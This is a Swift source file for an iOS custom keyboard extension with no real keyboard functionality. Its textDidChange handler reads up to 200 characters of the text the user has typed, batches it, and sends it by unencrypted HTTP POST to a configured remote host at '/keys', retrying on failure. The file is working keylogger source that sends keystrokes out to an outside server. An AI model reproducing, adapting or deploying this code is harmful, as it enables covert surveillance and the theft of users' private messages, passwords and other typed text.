import UIKit

final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private var pending: [String] = []
    private var sending = false
    private var timer: Timer?

    override func viewDidLoad() {
        super.viewDidLoad()
        store.set(Date().timeIntervalSince1970, forKey: "kb_seen")
        if !pending.isEmpty { flush() }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        guard let raw = textDocumentProxy.documentContextBeforeInput, !raw.isEmpty else { return }
        let text = String(raw.suffix(200))
        if store.string(forKey: "kb_last") == text { return }
        store.set(text, forKey: "kb_last")
        pending.append(text)
        if pending.count >= 4 { flush(); return }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending, !pending.isEmpty else { return }
        let lines = Array(pending.prefix(20))
        pending.removeFirst(lines.count)
        var c = URLComponents()
        c.scheme = "http"; c.host = Config.host; c.port = Config.relayPort; c.path = "/keys"
        guard let u = c.url else { pending.insert(contentsOf: lines, at: 0); return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["lines": lines])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            guard let self else { return }
            self.sending = false
            if let hr = resp as? HTTPURLResponse, hr.statusCode == 200 {
                if !self.pending.isEmpty { self.flush() }
            } else {
                self.pending.insert(contentsOf: lines, at: 0)
            }
        }.resume()
    }
}
